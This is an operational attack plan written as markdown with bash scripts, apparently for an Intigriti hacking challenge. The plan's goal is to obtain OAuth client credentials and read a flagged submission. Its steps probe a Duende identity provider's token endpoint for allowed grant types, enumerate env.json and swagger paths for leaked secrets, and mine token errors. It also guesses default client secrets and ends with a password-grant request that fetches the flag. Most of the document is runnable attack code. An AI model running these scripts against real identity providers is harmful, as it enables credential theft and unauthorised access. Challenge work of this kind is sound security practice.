# Pass 64 — Client Secret Hunt (CORRECTED)

## Goal

Get credentials (client_secret + client_id, or a token/PAT with company_api
scope) that let us read `FLAGPROJECT-MSH5B19R`'s pocDescription.

## What we know

- IdP: `login.pwn.intigriti.rocks`
- Token endpoint: `/connect/token`
- BFF: `app.pwn.intigriti.rocks` (ASP.NET, Duende BFF v4, YARP)
- Clients: `bff-init`, `bff-researcher`, `bff-company`, `bff-support`, `bff-reward-system`
- All confidential clients (require client_secret)
- Grant types supported by IdP: authorization_code, client_credentials,
  refresh_token, implicit, password, device_code, CIBA, token-exchange
- Company external API: `/external/company/v1/submissions/FLAGPROJECT-MSH5B19R` → 401

**SPA password grant flow** (gated by `isDevMode()` which is false in prod):
```
loadAccessToken():
  grant_type=password
  scope="user_api core_api company_api groups_api feature_api support_api
         configuration_api communication_api external_integrations_api
         researcher_profile_api researcher_external_api_platform
         invoice_api baselinescanner_api ai_agents_api"
  username=this.getEnv('username')
  password=this.getEnv('password')
  client_id=this.getEnv('client_id')
  client_secret=this.getEnv('client_secret')
  → POST ${identity}/connect/token
```

All four creds come from `env.json`. The researcher env.json has 16 keys
but NOT these four. They exist in a DIFFERENT env.json (agent/embedded/dev build).

**Pass 43 already targeted this** but results were never saved. Re-running
with corrections below.

## Correction: client_credentials may not work

BFF clients are configured for `authorization_code + PKCE`, not necessarily
`client_credentials`. A leaked secret alone may not be enough if
`client_credentials` grant isn't allowed for that client.

**Step 0: Grant map** — Before any brute-forcing, determine which clients
accept which grant types.

## Constraints

- Rate: ~1 req/2.5s (use 3s delays)
- `X-Intigriti-Username: treyky` header required
- Valid session cookie required for authenticated endpoints

---

## STEP 0: Grant Type Map (RUN FIRST)

```bash
IDP="https://login.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

echo "=== Discovery doc ==="
curl -s "$IDP/.well-known/openid-configuration" | python3 -m json.tool 2>/dev/null || \
curl -s "$IDP/.well-known/openid-configuration"
sleep 3

echo -e "\n=== Grant map: client_credentials with wrong secret ==="
for C in bff-init bff-researcher bff-company bff-support bff-reward-system; do
  echo -n "$C → "
  curl -s -X POST "$IDP/connect/token" -H "$HDR" \
    -d "grant_type=client_credentials&client_id=$C&client_secret=wrong" | head -c 300
  echo
  sleep 3
done

echo -e "\n=== Grant map: password with wrong secret ==="
for C in bff-init bff-researcher bff-company bff-support bff-reward-system; do
  echo -n "$C → "
  curl -s -X POST "$IDP/connect/token" -H "$HDR" \
    -d "grant_type=password&client_id=$C&client_secret=wrong&username=test&password=test" | head -c 300
  echo
  sleep 3
done

echo -e "\n=== Grant map: device_authorization ==="
for C in bff-init bff-researcher bff-company bff-support bff-reward-system; do
  echo -n "$C → "
  curl -s -X POST "$IDP/connect/deviceauthorization" -H "$HDR" \
    -d "client_id=$C&scope=openid" | head -c 300
  echo
  sleep 3
done

echo -e "\n=== Grant map: CIBA ==="
for C in bff-init bff-researcher bff-company bff-support bff-reward-system; do
  echo -n "$C → "
  curl -s -X POST "$IDP/connect/ciba" -H "$HDR" \
    -d "client_id=$C&scope=openid&login_hint=test@test.com" | head -c 300
  echo
  sleep 3
done
```

**Decision tree for each client:**
- `invalid_client` → client exists but wrong secret. Grant MAY be enabled.
- `unauthorized_client` → grant type NOT allowed for this client. Skip it.
- `invalid_scope` → grant works, scope is wrong. This is GOOD — means the
  grant type is allowed. Try with correct scopes.
- `invalid_grant` → grant type works but credentials wrong. Also GOOD.

Record which clients allow which grants. This tells us what a leaked secret
could actually do.

---

## STEP 1: BFF Diagnostics (one request each)

```bash
BASE="https://app.pwn.intigriti.rocks"
COOKIE="__Host-Intigriti.Web.Researcher=<YOUR_COOKIE>"
CSRF="<YOUR_CSRF_COOKIE_VALUE>"

echo "=== /bff/diagnostics ==="
curl -sv "$BASE/bff/diagnostics" \
  -H "X-CSRF: 1" -H "X-Intigriti-Username: treyky" \
  -b "__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
  2>&1 | tail -30
sleep 3

echo -e "\n=== /bff/user ==="
curl -sv "$BASE/bff/user" \
  -H "X-CSRF: 1" -H "X-Intigriti-Username: treyky" \
  -b "__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
  2>&1 | tail -30
```

If `/bff/diagnostics` returns 404, it's not enabled (opt-in feature). Move on.
If it returns JSON with session/token/config info, examine everything.

---

## STEP 2: Portal env.json Files (HIGHEST VALUE)

This is the single most likely config leak. The SPA reads credentials from
`env.json`. Different portals might have different configs. The agent/embedded
build might have client_id + client_secret in its env.json.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

echo "=== Portal env.json files ==="
for PORTAL in researcher company support triage admin dashboard developer bot \
              agent agents embedded internal service ai reward; do
  RESP=$(curl -s -w "\n%{http_code}" -H "$HDR" \
    "$BASE/$PORTAL/assets/config/env.json")
  CODE=$(echo "$RESP" | tail -1)
  BODY=$(echo "$RESP" | sed '$d')
  LEN=${#BODY}

  if [ "$CODE" != "404" ] && [ "$CODE" != "403" ] && [ "$LEN" -lt 50000 ]; then
    echo "[$CODE ${LEN}B] /$PORTAL/assets/config/env.json"
    echo "$BODY" | head -c 2000
    echo
    # Check for credentials
    if echo "$BODY" | grep -qi "client_id\|client_secret\|password\|identity"; then
      echo "*** CREDENTIALS FOUND! ***"
    fi
  fi
  sleep 2
done

echo -e "\n=== Env file variants at researcher path ==="
for V in env.agent.json env.embedded.json env.local.json env.development.json \
         env.dev.json env.staging.json env.bot.json env.triage.json \
         env.company.json env.support.json env.internal.json env.service.json; do
  RESP=$(curl -s -w "\n%{http_code}" -H "$HDR" \
    "$BASE/researcher/assets/config/$V")
  CODE=$(echo "$RESP" | tail -1)
  BODY=$(echo "$RESP" | sed '$d')
  LEN=${#BODY}
  if [ "$CODE" != "404" ] && [ "$CODE" != "403" ] && [ "$LEN" -lt 50000 ]; then
    echo "[$CODE ${LEN}B] /researcher/assets/config/$V"
    echo "$BODY" | head -c 2000
    echo
    if echo "$BODY" | grep -qi "client_id\|client_secret\|password"; then
      echo "*** CREDENTIALS FOUND! ***"
    fi
  fi
  sleep 1.5
done

echo -e "\n=== Root/alt paths ==="
for P in /assets/config/env.json /config/env.json /env.json \
         /agent/assets/config/env.json /agents/assets/config/env.json \
         /embedded/assets/config/env.json; do
  RESP=$(curl -s -w "\n%{http_code}" -H "$HDR" "$BASE$P")
  CODE=$(echo "$RESP" | tail -1)
  BODY=$(echo "$RESP" | sed '$d')
  LEN=${#BODY}
  if [ "$CODE" != "404" ] && [ "$CODE" != "403" ] && [ "$LEN" -lt 50000 ]; then
    echo "[$CODE ${LEN}B] $P"
    echo "$BODY" | head -c 2000
    if echo "$BODY" | grep -qi "client_id\|client_secret"; then
      echo "*** CREDENTIALS FOUND! ***"
    fi
  fi
  sleep 1.5
done

echo -e "\n=== embedded.pwn.intigriti.rocks ==="
EMB="https://embedded.pwn.intigriti.rocks"
for P in / /index.html /assets/config/env.json /env.json \
         /researcher/assets/config/env.json; do
  RESP=$(curl -sv -w "\n%{http_code}" -H "$HDR" "$EMB$P" 2>&1)
  CODE=$(echo "$RESP" | tail -1)
  echo "[$CODE] embedded$P"
  echo "$RESP" | grep -i "content-type\|location\|set-cookie" | head -3
  echo "$RESP" | tail -n +2 | head -c 500
  echo
  sleep 2
done
```

**IMPORTANT:** Any 200 — check if it's JSON or SPA fallback HTML. Only JSON
with credentials matters.

---

## STEP 3: Company Swagger (follow the 302)

```bash
API="https://api.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

echo "=== Company swagger (follow redirects) ==="
curl -svL -H "$HDR" "$API/external/company/swagger" 2>&1 | head -c 5000
sleep 3

for P in /external/company/swagger/v1/swagger.json \
         /external/company/swagger/v2/swagger.json \
         /external/company/swagger.json \
         /external/company/openapi.json \
         /swagger/v1/swagger.json \
         /swagger.json; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" -H "$HDR" "$API$P")
  if [ "$STATUS" != "404" ] && [ "$STATUS" != "403" ]; then
    echo "[HIT $STATUS] $P"
    curl -s -H "$HDR" "$API$P" | head -c 3000
    echo
  fi
  sleep 2
done
```

---

## STEP 4: Configuration API (already-proven live endpoints)

Pass 42 found `/api/configuration/industries` and `/api/configuration/skills`
return 200. Enumerate this backend for credential/integration endpoints.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"
COOKIE="<YOUR_COOKIE>"
CSRF="<YOUR_CSRF>"
CH="__Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF"

for P in /api/configuration /api/configuration/ \
         /api/configuration/env /api/configuration/settings \
         /api/configuration/clients /api/configuration/integrations \
         /api/configuration/connections /api/configuration/oauth \
         /api/configuration/credentials /api/configuration/features \
         /api/configuration/roles /api/configuration/scopes \
         /api/configuration/permissions /api/configuration/applications; do
  RESP=$(curl -s -w "\n%{http_code}" -H "$HDR" -H "Cookie: $CH" \
    -H "Accept: application/json" "$BASE$P")
  CODE=$(echo "$RESP" | tail -1)
  BODY=$(echo "$RESP" | sed '$d')
  LEN=${#BODY}
  if [ "$LEN" -lt 50000 ] && [ "$CODE" != "404" ]; then
    echo "[$CODE] $P"
    echo "${BODY:0:400}"
    echo
  fi
  sleep 2
done
```

---

## STEP 5: Token Endpoint Error Mining (small, targeted)

NOT a brute force. Just check if error messages leak anything useful.

```bash
IDP="https://login.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Does the error message differ for valid vs invalid client_id?
echo "=== Error differentiation ==="
echo -n "valid client, wrong secret: "
curl -s -X POST "$IDP/connect/token" -H "$HDR" \
  -d "grant_type=client_credentials&client_id=bff-init&client_secret=wrong" | head -c 500
echo
sleep 3

echo -n "invalid client: "
curl -s -X POST "$IDP/connect/token" -H "$HDR" \
  -d "grant_type=client_credentials&client_id=fake-client&client_secret=wrong" | head -c 500
echo
sleep 3

# Try a few obvious defaults for the agent-mode env.json credentials
echo -e "\n=== Agent-mode credential guesses ==="
for CLIENT in bff-init bff-company; do
  for SECRET in "secret" "$CLIENT" "intigriti" "pwn-secret" "captureourflags"; do
    RESP=$(curl -s -X POST "$IDP/connect/token" -H "$HDR" \
      -d "grant_type=password&client_id=$CLIENT&client_secret=$SECRET&username=agent@intigriti.com&password=agent&scope=openid")
    if ! echo "$RESP" | grep -q "invalid_client"; then
      echo "[NOT invalid_client] $CLIENT / $SECRET → $RESP"
    fi
    sleep 2
  done
done
```

---

## STEP 6: `/_configuration/{clientId}` (one quick check)

Old ASP.NET endpoint. Unlikely on Duende BFF v4 but costs one request.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

curl -sv -H "$HDR" "$BASE/_configuration/bff-company" 2>&1 | tail -20
```

If 404/SPA fallback, skip entirely.

---

## STEP 7: Chunk File Hunt for iB$1

`iB$1` = `tr` exported from `chunk-BO517Sam.js`. This is likely Angular's
`isDevMode()`. Download the chunk and confirm — if it IS isDevMode, then
the password grant flow only runs in dev builds, and we need the dev build's
env.json.

```bash
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

# Fetch the chunk that defines iB$1
echo "=== chunk-BO517Sam.js ==="
curl -s -H "$HDR" "$BASE/researcher/chunk-BO517Sam.js" -o /tmp/chunk-BO517Sam.js
SIZE=$(wc -c < /tmp/chunk-BO517Sam.js 2>/dev/null)
echo "Size: $SIZE"

# If it's the SPA catch-all (>100KB HTML), the hash has rotated
if [ "$SIZE" -gt 100000 ]; then
  echo "Chunk hash rotated — this is SPA fallback HTML"
  # Get current chunk names from the HTML shell
  curl -s -H "$HDR" "$BASE/researcher/" | grep -oP 'src="[^"]*chunk[^"]*"' | head -20
else
  # Search for isDevMode or the function definition
  grep -oP '.{0,100}(isDevMode|isDev|devMode|isProduction).{0,100}' /tmp/chunk-BO517Sam.js | head -10
  # Search for the 'tr' export
  grep -oP 'function tr\b.{0,200}|var tr\s*=.{0,200}|let tr\s*=.{0,200}|const tr\s*=.{0,200}' /tmp/chunk-BO517Sam.js | head -10
fi
```

---

## EXECUTION ORDER

1. **Step 0** — Grant map (tells us what a leaked secret can do)
2. **Step 1** — BFF diagnostics (one request each)
3. **Step 2** — Portal env.json files (highest value target)
4. **Step 3** — Company swagger
5. **Step 4** — Configuration API
6. **Step 5** — Token endpoint errors (small, targeted)
7. **Step 6** — `/_configuration` (one request)
8. **Step 7** — Chunk file for iB$1 definition

## What counts as a win

- env.json with `client_id` + `client_secret` + `username` + `password`
- `/bff/diagnostics` exposing session tokens or client config
- Swagger doc revealing internal auth endpoints
- Grant map showing `client_credentials` IS allowed → then brute force is worthwhile
- Grant map showing `unauthorized_client` for all → then a secret is useless
  for that grant, pivot to finding a token directly

## After finding credentials

If env.json found with all four fields, immediately run the password grant:

```bash
curl -X POST "https://login.pwn.intigriti.rocks/connect/token" \
  -H "X-Intigriti-Username: treyky" \
  -d "grant_type=password&client_id=<CID>&client_secret=<SECRET>&username=<USER>&password=<PASS>&scope=company_api"

# Then fetch the flag
curl -H "Authorization: Bearer <TOKEN>" \
  -H "X-Intigriti-Username: treyky" \
  "https://api.pwn.intigriti.rocks/external/company/v1/submissions/FLAGPROJECT-MSH5B19R"
```
